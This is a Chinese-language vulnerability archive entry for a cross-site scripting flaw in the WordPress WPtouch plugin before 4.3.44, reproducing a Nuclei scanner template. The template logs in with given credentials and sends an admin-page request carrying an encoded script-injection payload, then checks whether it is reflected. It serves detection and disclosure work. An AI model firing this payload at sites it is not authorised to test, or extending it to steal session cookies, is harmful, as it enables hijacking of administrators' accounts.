---
title: 'wptouch-xss: WordPress WPtouch <4.3.44 - Cross-Site Scripting'
cve: ''
severity: 中危
type: ''
vendor: bravenewcode
product: WordPress WPtouch
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wptouch-xss.yaml
biupoc_url: https://poc.biu.life/ti/N49oFvkcnTXwkmpfeH_O3izwVscY436dwwG1xdm8ZXu6WPYN5nng-0hep44VkKIBOhyPlUCyoRJvdXJdqNtIDUstvdrtIKEgu0n15yV6IlY0VA
references:
- https://wpscan.com/vulnerability/7dbd8348-9c5d-4d62-a0f4-2b7c2b7e58e4/
- https://github.com/projectdiscovery/nuclei-templates/issues/5488
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wptouch
- https://wpscan.com/plugin/wptouch/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-wptouch-cross-site-scripting-4-3-42/
- https://solidwp.com/blog/wordpress-vulnerability-report-august-31-2022/
- https://focuswp.co/watch-out-wednesday-august-31-2022/
---

# wptouch-xss: WordPress WPtouch <4.3.44 - Cross-Site Scripting

> 数据来源：[BiuPoC](https://poc.biu.life/ti/N49oFvkcnTXwkmpfeH_O3izwVscY436dwwG1xdm8ZXu6WPYN5nng-0hep44VkKIBOhyPlUCyoRJvdXJdqNtIDUstvdrtIKEgu0n15yV6IlY0VA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：WordPress WPtouch
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress WPtouch plugin prior to 4.3.44 contains a cross-site scripting vulnerability. The plugin does not escape some URLs before outputting them back in attributes. An attacker can inject arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.

## PoC

```yaml
id: wptouch-xss

info:
  name: WordPress WPtouch <4.3.44 - Cross-Site Scripting
  author: akincibor
  severity: medium
  description: |
    WordPress WPtouch plugin prior to 4.3.44 contains a cross-site scripting vulnerability. The plugin does not escape some URLs before outputting them back in attributes. An attacker can inject arbitrary script in the browser of an unsuspecting user in the context of the affected site. This can allow the attacker to steal cookie-based authentication credentials and launch other attacks.
  reference:
    - https://wpscan.com/vulnerability/7dbd8348-9c5d-4d62-a0f4-2b7c2b7e58e4
    - https://wordpress.org/plugins/wptouch/advanced/
  classification:
    cvss-metrics: CVSS:3.1/AV:N/AC:L/PR:L/UI:R/S:C/C:L/I:L/A:N
    cvss-score: 5.4
    cwe-id: CWE-80
  metadata:
    max-request: 2
  tags: wp-plugin,wp,wordpress,xss,authenticated,wptouch,wpscan,vuln

http:
  - raw:
      - |
        POST /wp-login.php HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        log={{username}}&pwd={{password}}&wp-submit=Log+In&testcookie=1
      - |
        GET /wp-admin/admin.php?page=wptouch-admin-license&a%22%3E%3Cscript%3Ealert%28document.domain%29%3C%2Fscript%3E HTTP/1.1
        Host: {{Hostname}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"><script>alert(document.domain)</script>'

      - type: word
        part: body
        words:
          - 'WPtouchCustom'
          - 'WPtouchAjax'
          - 'toplevel_page_wptouch-admin'
        condition: or

      - type: word
        part: header
        words:
          - text/html

      - type: status
        status:
          - 200
# digest: 490a0046304402204c9cdb79935d273c101d2d53728905dda8a9fc73b5e75dd8a02f1d346df68cc902200d58a2802953ee9de25f6b99ee22054887b203aa0e3bebbd5a01c896a844b5e5:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_wptouch-xss-wordpress-wptouch-4-3-44-cross-site-scripting.yaml`](../../pocs/2025/2025_wptouch-xss-wordpress-wptouch-4-3-44-cross-site-scripting.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/wptouch-xss.yaml
- https://wpscan.com/vulnerability/7dbd8348-9c5d-4d62-a0f4-2b7c2b7e58e4/
- https://github.com/projectdiscovery/nuclei-templates/issues/5488
- https://www.wordfence.com/threat-intel/vulnerabilities/wordpress-plugins/wptouch
- https://wpscan.com/plugin/wptouch/
- https://www.acunetix.com/vulnerabilities/web/wordpress-plugin-wptouch-cross-site-scripting-4-3-42/
- https://solidwp.com/blog/wordpress-vulnerability-report-august-31-2022/
- https://focuswp.co/watch-out-wednesday-august-31-2022/
